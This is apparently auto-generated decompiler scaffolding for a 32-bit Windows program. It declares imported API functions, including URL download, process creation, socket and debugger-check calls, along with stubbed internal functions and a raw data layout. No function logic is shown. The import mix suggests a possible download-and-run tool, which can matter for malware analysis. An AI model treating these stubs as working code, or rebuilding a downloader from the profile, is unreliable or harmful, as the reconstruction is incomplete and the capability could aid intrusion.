#define CloseHandle CloseHandle_of_headers
#define CompareStringW CompareStringW_of_headers
#define CreateFileA CreateFileA_of_headers
#define CreateFileW CreateFileW_of_headers
#define CreateProcessA CreateProcessA_of_headers
#define DecodePointer DecodePointer_of_headers
#define EncodePointer EncodePointer_of_headers
#define EnterCriticalSection EnterCriticalSection_of_headers
#define ExitProcess ExitProcess_of_headers
#define FreeEnvironmentStringsW FreeEnvironmentStringsW_of_headers
#define GetACP GetACP_of_headers
#define GetCPInfo GetCPInfo_of_headers
#define GetConsoleCP GetConsoleCP_of_headers
#define GetConsoleMode GetConsoleMode_of_headers
#define GetCurrentProcess GetCurrentProcess_of_headers
#define GetCurrentProcessId GetCurrentProcessId_of_headers
#define GetCurrentThreadId GetCurrentThreadId_of_headers
#define GetEnvironmentStringsW GetEnvironmentStringsW_of_headers
#define GetExitCodeProcess GetExitCodeProcess_of_headers
#define GetFileAttributesA GetFileAttributesA_of_headers
#define GetFileType GetFileType_of_headers
#define GetLastError GetLastError_of_headers
#define GetModuleFileNameA GetModuleFileNameA_of_headers
#define GetModuleFileNameW GetModuleFileNameW_of_headers
#define GetModuleHandleW GetModuleHandleW_of_headers
#define GetOEMCP GetOEMCP_of_headers
#define GetProcAddress GetProcAddress_of_headers
#define GetProcessHeap GetProcessHeap_of_headers
#define GetStartupInfoW GetStartupInfoW_of_headers
#define GetStdHandle GetStdHandle_of_headers
#define GetStringTypeW GetStringTypeW_of_headers
#define GetSystemTimeAsFileTime GetSystemTimeAsFileTime_of_headers
#define GetTickCount GetTickCount_of_headers
#define HeapAlloc HeapAlloc_of_headers
#define HeapCreate HeapCreate_of_headers
#define HeapFree HeapFree_of_headers
#define HeapReAlloc HeapReAlloc_of_headers
#define HeapSize HeapSize_of_headers
#define InitializeCriticalSectionAndSpinCount InitializeCriticalSectionAndSpinCount_of_headers
#define InterlockedDecrement InterlockedDecrement_of_headers
#define InterlockedIncrement InterlockedIncrement_of_headers
#define InternetCloseHandle InternetCloseHandle_of_headers
#define InternetOpenUrlW InternetOpenUrlW_of_headers
#define InternetOpenW InternetOpenW_of_headers
#define InternetReadFile InternetReadFile_of_headers
#define IsDebuggerPresent IsDebuggerPresent_of_headers
#define IsProcessorFeaturePresent IsProcessorFeaturePresent_of_headers
#define IsValidCodePage IsValidCodePage_of_headers
#define LCMapStringW LCMapStringW_of_headers
#define LeaveCriticalSection LeaveCriticalSection_of_headers
#define MultiByteToWideChar MultiByteToWideChar_of_headers
#define OutputDebugStringW OutputDebugStringW_of_headers
#define QueryPerformanceCounter QueryPerformanceCounter_of_headers
#define RaiseException RaiseException_of_headers
#define ReadFile ReadFile_of_headers
#define RtlUnwind RtlUnwind_of_headers
#define SetEndOfFile SetEndOfFile_of_headers
#define SetEnvironmentVariableA SetEnvironmentVariableA_of_headers
#define SetFilePointer SetFilePointer_of_headers
#define SetHandleCount SetHandleCount_of_headers
#define SetLastError SetLastError_of_headers
#define SetStdHandle SetStdHandle_of_headers
#define SetUnhandledExceptionFilter SetUnhandledExceptionFilter_of_headers
#define Sleep Sleep_of_headers
#define TerminateProcess TerminateProcess_of_headers
#define TlsAlloc TlsAlloc_of_headers
#define TlsGetValue TlsGetValue_of_headers
#define TlsSetValue TlsSetValue_of_headers
#define UnhandledExceptionFilter UnhandledExceptionFilter_of_headers
#define WS2_32_115 WS2_32_115_of_headers
#define WS2_32_12 WS2_32_12_of_headers
#define WS2_32_52 WS2_32_52_of_headers
#define WaitForSingleObject WaitForSingleObject_of_headers
#define WideCharToMultiByte WideCharToMultiByte_of_headers
#define WriteConsoleW WriteConsoleW_of_headers
#define WriteFile WriteFile_of_headers
#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

#undef CloseHandle
#undef CompareStringW
#undef CreateFileA
#undef CreateFileW
#undef CreateProcessA
#undef DecodePointer
#undef EncodePointer
#undef EnterCriticalSection
#undef ExitProcess
#undef FreeEnvironmentStringsW
#undef GetACP
#undef GetCPInfo
#undef GetConsoleCP
#undef GetConsoleMode
#undef GetCurrentProcess
#undef GetCurrentProcessId
#undef GetCurrentThreadId
#undef GetEnvironmentStringsW
#undef GetExitCodeProcess
#undef GetFileAttributesA
#undef GetFileType
#undef GetLastError
#undef GetModuleFileNameA
#undef GetModuleFileNameW
#undef GetModuleHandleW
#undef GetOEMCP
#undef GetProcAddress
#undef GetProcessHeap
#undef GetStartupInfoW
#undef GetStdHandle
#undef GetStringTypeW
#undef GetSystemTimeAsFileTime
#undef GetTickCount
#undef HeapAlloc
#undef HeapCreate
#undef HeapFree
#undef HeapReAlloc
#undef HeapSize
#undef InitializeCriticalSectionAndSpinCount
#undef InterlockedDecrement
#undef InterlockedIncrement
#undef InternetCloseHandle
#undef InternetOpenUrlW
#undef InternetOpenW
#undef InternetReadFile
#undef IsDebuggerPresent
#undef IsProcessorFeaturePresent
#undef IsValidCodePage
#undef LCMapStringW
#undef LeaveCriticalSection
#undef MultiByteToWideChar
#undef OutputDebugStringW
#undef QueryPerformanceCounter
#undef RaiseException
#undef ReadFile
#undef RtlUnwind
#undef SetEndOfFile
#undef SetEnvironmentVariableA
#undef SetFilePointer
#undef SetHandleCount
#undef SetLastError
#undef SetStdHandle
#undef SetUnhandledExceptionFilter
#undef Sleep
#undef TerminateProcess
#undef TlsAlloc
#undef TlsGetValue
#undef TlsSetValue
#undef UnhandledExceptionFilter
#undef WS2_32_115
#undef WS2_32_12
#undef WS2_32_52
#undef WaitForSingleObject
#undef WideCharToMultiByte
#undef WriteConsoleW
#undef WriteFile
typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

static __inline int SBORROW4_of(uint32_t a, uint32_t b) { const uint32_t r = (uint32_t)(a - b); return (int)((uint32_t)(((a ^ b)) & (a ^ r)) >> 31); }
static void UNRECOVERED_here(void) { for (;;) __debugbreak(); }
void *_alloca(size_t);
void *memcpy(void *, const void *, size_t);
#ifndef CONCAT44
#define CONCAT44(high, low) ((uint64_t)((uint64_t)(high) << 32 | ((uint32_t)(low))))
#endif
#ifndef SBORROW4
#define SBORROW4(a, b) SBORROW4_of((uint32_t)(a), (uint32_t)(b))
#endif
#ifndef UNRECOVERED
#define UNRECOVERED() UNRECOVERED_here() // what the program does there is not known: it stops
#endif
#ifndef rep_movsd
#define rep_movsd(to, from, bytes) __movsd((unsigned long *)(to), (const unsigned long *)(from), (bytes) / 4)
#endif

// of other modules: what they take is not known, they are declared as what the calls read of them
__declspec(dllimport) int __stdcall CloseHandle(int);
__declspec(dllimport) int __stdcall CompareStringW(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall CreateFileA(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall CreateFileW(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall CreateProcessA(int, int, int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall DecodePointer(int);
__declspec(dllimport) int __stdcall EncodePointer(int);
__declspec(dllimport) int __stdcall EnterCriticalSection(int);
__declspec(dllimport) int __stdcall ExitProcess(int);
__declspec(dllimport) int __stdcall FreeEnvironmentStringsW(int);
__declspec(dllimport) int __stdcall GetACP(void);
__declspec(dllimport) int __stdcall GetCPInfo(int, int);
__declspec(dllimport) int __stdcall GetConsoleCP(void);
__declspec(dllimport) int __stdcall GetConsoleMode(int, int);
__declspec(dllimport) int __stdcall GetCurrentProcess(void);
__declspec(dllimport) int __stdcall GetCurrentProcessId(void);
__declspec(dllimport) int __stdcall GetCurrentThreadId(void);
__declspec(dllimport) int __stdcall GetEnvironmentStringsW(void);
__declspec(dllimport) int __stdcall GetExitCodeProcess(int, int);
__declspec(dllimport) int __stdcall GetFileAttributesA(int);
__declspec(dllimport) int __stdcall GetFileType(int);
__declspec(dllimport) int __stdcall GetLastError(void);
__declspec(dllimport) int __stdcall GetModuleFileNameA(int, int, int);
__declspec(dllimport) int __stdcall GetModuleFileNameW(int, int, int);
__declspec(dllimport) int __stdcall GetModuleHandleW(int);
__declspec(dllimport) int __stdcall GetOEMCP(void);
__declspec(dllimport) int __stdcall GetProcAddress(int, int);
__declspec(dllimport) int __stdcall GetProcessHeap(void);
__declspec(dllimport) int __stdcall GetStartupInfoW(int);
__declspec(dllimport) int __stdcall GetStdHandle(int);
__declspec(dllimport) int __stdcall GetStringTypeW(int, int, int, int);
__declspec(dllimport) int __stdcall GetSystemTimeAsFileTime(int);
__declspec(dllimport) int __stdcall GetTickCount(void);
__declspec(dllimport) int __stdcall HeapAlloc(int, int, int);
__declspec(dllimport) int __stdcall HeapCreate(int, int, int);
__declspec(dllimport) int __stdcall HeapFree(int, int, int);
__declspec(dllimport) int __stdcall HeapReAlloc(int, int, int, int);
__declspec(dllimport) int __stdcall HeapSize(int, int, int);
__declspec(dllimport) int __stdcall InitializeCriticalSectionAndSpinCount(int, int);
__declspec(dllimport) int __stdcall InterlockedDecrement(int);
__declspec(dllimport) int __stdcall InterlockedIncrement(int);
__declspec(dllimport) int __stdcall InternetCloseHandle(int);
__declspec(dllimport) int __stdcall InternetOpenUrlW(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall InternetOpenW(int, int, int, int, int);
__declspec(dllimport) int __stdcall InternetReadFile(int, int, int, int);
__declspec(dllimport) int __stdcall IsDebuggerPresent(void);
__declspec(dllimport) int __stdcall IsProcessorFeaturePresent(int);
__declspec(dllimport) int __stdcall IsValidCodePage(int);
__declspec(dllimport) int __stdcall LCMapStringW(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall LeaveCriticalSection(int);
__declspec(dllimport) int __stdcall MultiByteToWideChar(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall OutputDebugStringW(int);
__declspec(dllimport) int __stdcall QueryPerformanceCounter(int);
__declspec(dllimport) int __stdcall RaiseException(int, int, int, int);
__declspec(dllimport) int __stdcall ReadFile(int, int, int, int, int);
__declspec(dllimport) int __stdcall RtlUnwind(int, int, int, int);
__declspec(dllimport) int __stdcall SetEndOfFile(int);
__declspec(dllimport) int __stdcall SetEnvironmentVariableA(int, int);
__declspec(dllimport) int __stdcall SetFilePointer(int, int, int, int);
__declspec(dllimport) int __stdcall SetHandleCount(int);
__declspec(dllimport) int __stdcall SetLastError(int);
__declspec(dllimport) int __stdcall SetStdHandle(int, int);
__declspec(dllimport) int __stdcall SetUnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall Sleep(int);
__declspec(dllimport) int __stdcall TerminateProcess(int, int);
__declspec(dllimport) int __stdcall TlsAlloc(void);
__declspec(dllimport) int __stdcall TlsGetValue(int);
__declspec(dllimport) int __stdcall TlsSetValue(int, int);
__declspec(dllimport) int __stdcall UnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall WS2_32_115(int, int);
__declspec(dllimport) int __stdcall WS2_32_12(int);
__declspec(dllimport) int __stdcall WS2_32_52(int);
__declspec(dllimport) int __stdcall WaitForSingleObject(int, int);
__declspec(dllimport) int __stdcall WideCharToMultiByte(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteConsoleW(int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteFile(int, int, int, int, int);

// called, and not written here: they stop the program
uint64_t sub_401229() { for (;;) __debugbreak(); }
uint64_t sub_40122f() { for (;;) __debugbreak(); }
uint64_t sub_401780() { for (;;) __debugbreak(); }
uint64_t sub_401fe8() { for (;;) __debugbreak(); }
uint64_t sub_402011() { for (;;) __debugbreak(); }
uint64_t sub_402645() { for (;;) __debugbreak(); }
uint64_t sub_4026a1() { for (;;) __debugbreak(); }
uint64_t sub_4026ac() { for (;;) __debugbreak(); }
uint64_t sub_4026d3() { for (;;) __debugbreak(); }
uint64_t sub_4028bc() { for (;;) __debugbreak(); }
uint64_t sub_4028d0() { for (;;) __debugbreak(); }
uint64_t sub_402b4d() { for (;;) __debugbreak(); }
uint64_t sub_4030cd() { for (;;) __debugbreak(); }
uint64_t sub_403292() { for (;;) __debugbreak(); }
uint64_t sub_403570() { for (;;) __debugbreak(); }
uint64_t sub_40385f() { for (;;) __debugbreak(); }
uint64_t sub_404900() { for (;;) __debugbreak(); }
uint64_t sub_404e4d() { for (;;) __debugbreak(); }
uint64_t sub_404f96() { for (;;) __debugbreak(); }
uint64_t sub_4058dc() { for (;;) __debugbreak(); }
uint64_t sub_405a5a() { for (;;) __debugbreak(); }
uint64_t sub_405a8e() { for (;;) __debugbreak(); }
uint64_t sub_405aa0() { for (;;) __debugbreak(); }
uint64_t sub_405e01() { for (;;) __debugbreak(); }
uint64_t sub_40607f() { for (;;) __debugbreak(); }
uint64_t sub_406bbe() { for (;;) __debugbreak(); }
uint64_t sub_406c85() { for (;;) __debugbreak(); }
uint64_t sub_406d30() { for (;;) __debugbreak(); }
uint64_t sub_406d8c() { for (;;) __debugbreak(); }
uint64_t sub_406f33() { for (;;) __debugbreak(); }
uint64_t sub_40772f() { for (;;) __debugbreak(); }
uint64_t sub_40776c() { for (;;) __debugbreak(); }
uint64_t sub_407845() { for (;;) __debugbreak(); }
uint64_t sub_4078f0() { for (;;) __debugbreak(); }
uint64_t sub_407a07() { for (;;) __debugbreak(); }
uint64_t sub_407a13() { for (;;) __debugbreak(); }
uint64_t sub_407dea() { for (;;) __debugbreak(); }
uint64_t sub_407e0a() { for (;;) __debugbreak(); }
uint64_t sub_407e0e() { for (;;) __debugbreak(); }
uint64_t sub_407ff7() { for (;;) __debugbreak(); }
uint64_t sub_40819b() { for (;;) __debugbreak(); }
uint64_t sub_4081ae() { for (;;) __debugbreak(); }
uint64_t sub_40825b() { for (;;) __debugbreak(); }
uint64_t sub_408b85() { for (;;) __debugbreak(); }
uint64_t sub_409078() { for (;;) __debugbreak(); }
uint64_t sub_4091e2() { for (;;) __debugbreak(); }
uint64_t sub_4094fc() { for (;;) __debugbreak(); }
uint64_t sub_40976d() { for (;;) __debugbreak(); }
uint64_t sub_409925() { for (;;) __debugbreak(); }
uint64_t sub_4099b4() { for (;;) __debugbreak(); }
uint64_t sub_409be5() { for (;;) __debugbreak(); }
uint64_t sub_40a5e9() { for (;;) __debugbreak(); }
uint64_t sub_40a67a() { for (;;) __debugbreak(); }
uint64_t sub_40ac1c() { for (;;) __debugbreak(); }
uint64_t sub_40aed0() { for (;;) __debugbreak(); }
uint64_t sub_40b0fc() { for (;;) __debugbreak(); }
uint64_t sub_40b1fd() { for (;;) __debugbreak(); }
uint64_t sub_40b398() { for (;;) __debugbreak(); }
uint64_t sub_40b795() { for (;;) __debugbreak(); }
uint64_t sub_40b88f() { for (;;) __debugbreak(); }
uint64_t sub_40b8a0() { for (;;) __debugbreak(); }
uint64_t sub_40d88c() { for (;;) __debugbreak(); }
uint64_t sub_40dbb6() { for (;;) __debugbreak(); }
uint64_t asm_mov() { for (;;) __debugbreak(); }
uint64_t asm_pushfd() { for (;;) __debugbreak(); }

void __cdecl sub_401000();
int __cdecl sub_401030();
int __cdecl sub_4010c0();
void __cdecl sub_4011d0();
int __cdecl sub_4012a0();
int __cdecl sub_401350();
int __cdecl sub_4013f0();
int __fastcall sub_401460();
int __cdecl sub_401590();
void __cdecl sub_401c1c();
int __cdecl sub_401c2b();
int __cdecl sub_4022c0();
int __cdecl sub_402548();
__int64 __cdecl sub_402650();
int __cdecl sub_402a4d();
int __cdecl sub_402a56();
int __cdecl sub_402a5f();
int __cdecl sub_402a92();
int __cdecl sub_402f03();
int __cdecl sub_402fac();
int __cdecl sub_4030be();
void __cdecl sub_403258();
int __cdecl sub_4037d8();
int __fastcall sub_403bbb();
void __cdecl sub_4048a0();
void __cdecl sub_4048e5();
__int64 __fastcall sub_404f52();
int __fastcall sub_404f82();
int __cdecl sub_406084();
int __cdecl sub_406114();
int __cdecl sub_40630b();
int __cdecl sub_4064e2();
int __cdecl sub_406528();
int __cdecl sub_406531();
int __cdecl sub_406569();
int __cdecl sub_406572();
int __cdecl sub_4067ab();
int __cdecl sub_4067d8();
int __cdecl sub_406805();
int __cdecl sub_406832();
int __cdecl sub_406838();
int __cdecl sub_40683e();
int __cdecl sub_406844();
__int64 __cdecl sub_406850(unsigned int a1, unsigned __int8 a2, unsigned int a3);
__int64 __stdcall sub_4068d0();
int __cdecl sub_406a32();
__int64 __stdcall sub_406c00();
int __cdecl sub_406dad();
int __cdecl sub_406e94();
int __cdecl sub_406eca();
int __cdecl sub_406ed0();
int __cdecl sub_406f83();
int __cdecl sub_4070cd();
int __cdecl sub_4071a9();
int __cdecl sub_407343();
int __cdecl sub_4073fe();
int __cdecl sub_407495();
int __cdecl sub_4076da();
int __cdecl sub_407726();
int __cdecl sub_407738();
int __cdecl sub_4077a9();
int __cdecl sub_40784b();
int __cdecl sub_407854();
int __cdecl sub_40785d();
int __cdecl sub_4078d6();
int __cdecl sub_407a1f();
int __cdecl sub_407b9a();
int __cdecl sub_407c3d();
int __cdecl sub_407cde();
int __cdecl sub_407db7();
int __cdecl sub_407e23();
int __cdecl sub_407e34();
int __cdecl sub_408039();
int __cdecl sub_408048();
int __cdecl sub_408057();
int __cdecl sub_4081d0();
int __cdecl sub_408789();
int __cdecl sub_4087ce();
int __cdecl sub_408f21();
int __cdecl sub_408f80();
int __cdecl sub_40905e();
int __cdecl sub_4092d4();
int __cdecl sub_409464();
int __cdecl sub_4094ff();
int __cdecl sub_409508();
int __cdecl sub_409584();
int __cdecl sub_4098ce();
int __cdecl sub_409907();
void __cdecl sub_40ab75();
int __cdecl sub_40b618();
__int64 __stdcall sub_40b640();
int __cdecl sub_40b79e();
int __cdecl sub_40b7d1(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4);
int __cdecl sub_40b824(unsigned __int8 a1);
void __cdecl sub_40b86f();
int __cdecl sub_40b8cd();
int __cdecl sub_40beff();
int __cdecl sub_40c2dd();
int __cdecl sub_40c4c4();
int __cdecl sub_40c50a();
int __cdecl sub_40c5f1();
int __cdecl sub_40d62f();
int __cdecl sub_40d860();
int __cdecl sub_40dab0();
int __cdecl sub_406e63();
int __cdecl sub_40b4a6();
int __cdecl sub_406f75();
int __cdecl sub_4017a0();
int __cdecl sub_4018a0();
int __cdecl sub_401cc0();
int __cdecl sub_401d46();
int __cdecl sub_401e30();
int __cdecl sub_4020c3();
int __cdecl sub_4020cd();
void __cdecl sub_4020e4();
int __cdecl sub_4020ef();
int __cdecl sub_4022b6();
int __cdecl sub_40256f();
int __cdecl sub_4025dc();
int __cdecl sub_402648();
int __cdecl sub_4026f0();
void __cdecl sub_402770();
int __cdecl sub_402a0a();
void __cdecl sub_402a35();
void __cdecl sub_402c78();
int __cdecl sub_402c8d();
int __cdecl sub_402ca3();
int __cdecl sub_402cb9();
void __cdecl sub_402cd7();
int __cdecl sub_402cf5();
int __cdecl sub_402d1b();
int __cdecl sub_402eca();
int __cdecl sub_402f21();
int __cdecl sub_402f63();
int __cdecl sub_402f76();
int __cdecl sub_402f89();
int __cdecl sub_402fbb();
int __cdecl sub_403000(unsigned int a1, unsigned __int8 a2);
int __cdecl sub_4031f6();
int __cdecl sub_40321b();
int __cdecl sub_403248();
int __cdecl sub_4034fe();
int __cdecl sub_403759();
int __cdecl sub_40392d();
int __cdecl sub_403936();
int __cdecl sub_403a0d();
int __cdecl sub_403a4e();
int __cdecl sub_403a80();
int __cdecl sub_403abc();
int __cdecl sub_404a8f();
int __cdecl sub_404d26();
int __cdecl sub_404e50();
__int64 __cdecl sub_404e60();
__int64 __fastcall sub_404f9b();
int __cdecl sub_404fb2();
int __cdecl sub_405116();
int __cdecl sub_405813();
int __cdecl sub_4058df();
int __cdecl sub_4058e7();
int __cdecl sub_40590d();
__int64 __stdcall sub_406980();
int __cdecl sub_406a69();
int __cdecl sub_406b05();
int __cdecl sub_406bc1();
int __cdecl sub_406bc9();
int __fastcall sub_406c68();
void __fastcall sub_406c92();
void __fastcall sub_406cd2();
int __fastcall sub_406cf0();
int __fastcall sub_406d57();
int __stdcall sub_406ee7();
void __cdecl sub_407c35();
int __cdecl sub_407cf5();
int __cdecl sub_407dae();
int __cdecl sub_408080();
__int64 __cdecl sub_4080c0();
int __cdecl sub_408110();
int __cdecl sub_4083c7();
int __cdecl sub_40843c();
int __cdecl sub_408509();
int __cdecl sub_408524();
int __cdecl sub_408587();
int __cdecl sub_4085c6();
int __cdecl sub_408633();
int __cdecl sub_4086dd();
int __cdecl sub_4086f4();
int __cdecl sub_40881a();
int __cdecl sub_408868();
int __cdecl sub_4088ba();
int __cdecl sub_40896a();
int __cdecl sub_408981();
int __cdecl sub_40910f();
int __cdecl sub_4091eb();
int __cdecl sub_409241();
__int64 __cdecl sub_409270();
void __cdecl sub_409a4d();
int __cdecl sub_409b98();
int __cdecl sub_409c52();
int __cdecl sub_409dd0(unsigned __int8 a1, int a2);
int __cdecl sub_409e08(unsigned __int8 a1);
int __cdecl sub_409eb5(int a1, int a2, int a3, unsigned int a4, int a5, unsigned __int8 a6);
void __cdecl sub_40a67f();
int __cdecl sub_40a6ad();
int __cdecl sub_40a6cd();
int __cdecl sub_40a8d1();
int __cdecl sub_40a8eb();
int __cdecl sub_40aa37();
__int64 __cdecl sub_40ab94();
__int64 __cdecl sub_40ab97();
int __cdecl sub_40acfc();
int __cdecl sub_40ad06();
int __cdecl sub_40ad4f();
int __cdecl sub_40ad91();
int __cdecl sub_40aea7();
int __cdecl sub_40aefb();
int __cdecl sub_40af7c();
int __cdecl sub_40b002();
int __cdecl sub_40b06b();
int __cdecl sub_40b101();
int __cdecl sub_40b10a();
int __cdecl sub_40b131();
int __cdecl sub_40b203();
int __cdecl sub_40b2c1();
int __cdecl sub_40b4b6();
int __cdecl sub_40b4cc();
int __cdecl sub_40b590();
int __cdecl sub_40b94f();
int __cdecl sub_40b9fc();
int __cdecl sub_40ba6a();
int __cdecl sub_40bc35();
int __cdecl sub_40bc4f();
int __cdecl sub_40bebd();
int __cdecl sub_40bfe9();
int __cdecl sub_40c03b();
int __cdecl sub_40c09b();
void __cdecl sub_40c631();
void __cdecl sub_40c9a8();
void __cdecl sub_40ca11();
int __cdecl sub_40cb0f();
int __cdecl sub_40cd3a();
int __cdecl sub_40cd65();
int __cdecl sub_40cf1b();
int __cdecl sub_40d4d2();
int __cdecl sub_40d547();
int __cdecl sub_40d602();
int __cdecl sub_40d711();
int __cdecl sub_40d764();
int __cdecl sub_40d824();
int __cdecl sub_40d8de();
int __cdecl sub_40d996();

// variables of the program, as they are when it starts: their name says where they are
#pragma pack(push, 1)
struct data_40e1d4 { // next to each other, as in the program
  void *off_40e1d4[2];
  unsigned __int8 more_40e1dc[16];
  void *off_40e1ec[2];
  unsigned __int8 more_40e1f4[16];
  unsigned __int8 byte_40e204[24];
  unsigned __int8 byte_40e21c[32];
  unsigned __int8 byte_40e23c[8];
  unsigned __int8 byte_40e244[28]; // its end is not proven
  unsigned __int8 byte_40e260[28];
  unsigned __int8 byte_40e27c[36]; // its end is not proven
  unsigned __int8 byte_40e2a0[16]; // its end is not proven
  void *more_40e2b0[1];
  unsigned __int8 more_40e2b4[476];
  unsigned __int8 byte_40e490[104];
  unsigned __int8 byte_40e4f8[16]; // its end is not proven
  void *more_40e508[1];
  unsigned __int8 more_40e50c[180];
  unsigned __int8 byte_40e5c0[64]; // its end is not proven
  unsigned __int8 byte_40e600[80]; // its end is not proven
  unsigned __int8 byte_40e650[112]; // its end is not proven
  unsigned __int8 byte_40e6c0[112]; // its end is not proven
  unsigned __int8 byte_40e730[80]; // its end is not proven
  unsigned __int8 byte_40e780[112]; // its end is not proven
  unsigned __int8 byte_40e7f0[88];
  unsigned __int8 byte_40e848[72]; // its end is not proven
  unsigned __int8 byte_40e890[96]; // its end is not proven
  unsigned __int8 byte_40e8f0[88];
  unsigned __int8 byte_40e948[72]; // its end is not proven
  unsigned __int8 byte_40e990[88];
  unsigned __int8 byte_40e9e8[88]; // its end is not proven
  unsigned __int8 byte_40ea40[96]; // its end is not proven
  int dword_40eaa0[43];
  void *unnamed_40eb4c[1];
  unsigned __int8 byte_40eb50[76];
  unsigned __int8 byte_40eb9c[8];
  unsigned __int8 byte_40eba4[8];
  unsigned __int8 byte_40ebac[48];
  unsigned __int8 byte_40ebdc[100]; // its end is not proven
};
extern struct data_40e1d4 data_40e1d4;
#define off_40e1d4 data_40e1d4.off_40e1d4
#define off_40e1ec data_40e1d4.off_40e1ec
#define byte_40e204 data_40e1d4.byte_40e204
#define byte_40e21c data_40e1d4.byte_40e21c
#define byte_40e23c data_40e1d4.byte_40e23c
#define byte_40e244 data_40e1d4.byte_40e244
#define byte_40e260 data_40e1d4.byte_40e260
#define byte_40e27c data_40e1d4.byte_40e27c
#define byte_40e2a0 data_40e1d4.byte_40e2a0
#define byte_40e490 data_40e1d4.byte_40e490
#define byte_40e4f8 data_40e1d4.byte_40e4f8
#define byte_40e5c0 data_40e1d4.byte_40e5c0
#define byte_40e600 data_40e1d4.byte_40e600
#define byte_40e650 data_40e1d4.byte_40e650
#define byte_40e6c0 data_40e1d4.byte_40e6c0
#define byte_40e730 data_40e1d4.byte_40e730
#define byte_40e780 data_40e1d4.byte_40e780
#define byte_40e7f0 data_40e1d4.byte_40e7f0
#define byte_40e848 data_40e1d4.byte_40e848
#define byte_40e890 data_40e1d4.byte_40e890
#define byte_40e8f0 data_40e1d4.byte_40e8f0
#define byte_40e948 data_40e1d4.byte_40e948
#define byte_40e990 data_40e1d4.byte_40e990
#define byte_40e9e8 data_40e1d4.byte_40e9e8
#define byte_40ea40 data_40e1d4.byte_40ea40
#define dword_40eaa0 data_40e1d4.dword_40eaa0
#define byte_40eb50 data_40e1d4.byte_40eb50
#define byte_40eb9c data_40e1d4.byte_40eb9c
#define byte_40eba4 data_40e1d4.byte_40eba4
#define byte_40ebac data_40e1d4.byte_40ebac
#define byte_40ebdc data_40e1d4.byte_40ebdc
#define unk_40eaa4 (*(void * (*)[43])((char *)&data_40e1d4 + 2256))
struct data_40ed1c { // next to each other, as in the program
  void *off_40ed1c[2];
  unsigned __int8 more_40ed24[20];
  void *more_40ed38[1];
  void *off_40ed3c[1]; // its end is not proven
  unsigned __int8 byte_40ed40[32]; // its end is not proven
  unsigned __int8 byte_40ed60[160]; // its end is not proven
  unsigned __int8 byte_40ee00[212];
  unsigned __int8 byte_40eed4[20];
  unsigned __int8 byte_40eee8[40]; // its end is not proven
  unsigned __int8 byte_40ef10[20];
  unsigned __int8 byte_40ef24[8];
  unsigned __int8 byte_40ef2c[8];
  unsigned __int8 byte_40ef34[20];
  unsigned __int8 byte_40ef48[20];
  unsigned __int8 byte_40ef5c[16];
  unsigned __int8 byte_40ef6c[20]; // its end is not proven
  unsigned __int8 byte_40ef80[16]; // its end is not proven
  unsigned __int8 byte_40ef90[12];
  unsigned __int8 byte_40ef9c[12];
  unsigned __int8 byte_40efa8[12];
  unsigned __int8 byte_40efb4[12]; // its end is not proven
  unsigned __int8 byte_40efc0[20];
  unsigned __int8 byte_40efd4[16];
  unsigned __int8 byte_40efe4[8];
  unsigned __int8 byte_40efec[8];
  unsigned __int8 byte_40eff4[8];
  unsigned __int8 byte_40effc[8];
  unsigned __int8 byte_40f004[8];
  unsigned __int8 byte_40f00c[8];
  unsigned __int8 byte_40f014[8];
  unsigned __int8 byte_40f01c[8];
  unsigned __int8 byte_40f024[8];
  unsigned __int8 byte_40f02c[8];
  unsigned __int8 byte_40f034[8];
  unsigned __int8 byte_40f03c[8];
  unsigned __int8 byte_40f044[20];
  unsigned __int8 byte_40f058[16];
  unsigned __int8 byte_40f068[20];
  unsigned __int8 byte_40f07c[20]; // its end is not proven
  unsigned __int8 byte_40f090[16]; // its end is not proven
  unsigned __int8 byte_40f0a0[16]; // its end is not proven
  unsigned __int8 byte_40f0b0[16]; // its end is not proven
  unsigned __int8 byte_40f0c0[8];
  unsigned __int8 byte_40f0c8[8]; // its end is not proven
  unsigned __int8 byte_40f0d0[8];
  unsigned __int8 byte_40f0d8[8]; // its end is not proven
  unsigned __int8 byte_40f0e0[8];
  unsigned __int8 byte_40f0e8[8]; // its end is not proven
  unsigned __int8 byte_40f0f0[112]; // its end is not proven
};
extern struct data_40ed1c data_40ed1c;
#define off_40ed1c data_40ed1c.off_40ed1c
#define off_40ed3c data_40ed1c.off_40ed3c
#define byte_40ed40 data_40ed1c.byte_40ed40
#define byte_40ed60 data_40ed1c.byte_40ed60
#define byte_40ee00 data_40ed1c.byte_40ee00
#define byte_40eed4 data_40ed1c.byte_40eed4
#define byte_40eee8 data_40ed1c.byte_40eee8
#define byte_40ef10 data_40ed1c.byte_40ef10
#define byte_40ef24 data_40ed1c.byte_40ef24
#define byte_40ef2c data_40ed1c.byte_40ef2c
#define byte_40ef34 data_40ed1c.byte_40ef34
#define byte_40ef48 data_40ed1c.byte_40ef48
#define byte_40ef5c data_40ed1c.byte_40ef5c
#define byte_40ef6c data_40ed1c.byte_40ef6c
#define byte_40ef80 data_40ed1c.byte_40ef80
#define byte_40ef90 data_40ed1c.byte_40ef90
#define byte_40ef9c data_40ed1c.byte_40ef9c
#define byte_40efa8 data_40ed1c.byte_40efa8
#define byte_40efb4 data_40ed1c.byte_40efb4
#define byte_40efc0 data_40ed1c.byte_40efc0
#define byte_40efd4 data_40ed1c.byte_40efd4
#define byte_40efe4 data_40ed1c.byte_40efe4
#define byte_40efec data_40ed1c.byte_40efec
#define byte_40eff4 data_40ed1c.byte_40eff4
#define byte_40effc data_40ed1c.byte_40effc
#define byte_40f004 data_40ed1c.byte_40f004
#define byte_40f00c data_40ed1c.byte_40f00c
#define byte_40f014 data_40ed1c.byte_40f014
#define byte_40f01c data_40ed1c.byte_40f01c
#define byte_40f024 data_40ed1c.byte_40f024
#define byte_40f02c data_40ed1c.byte_40f02c
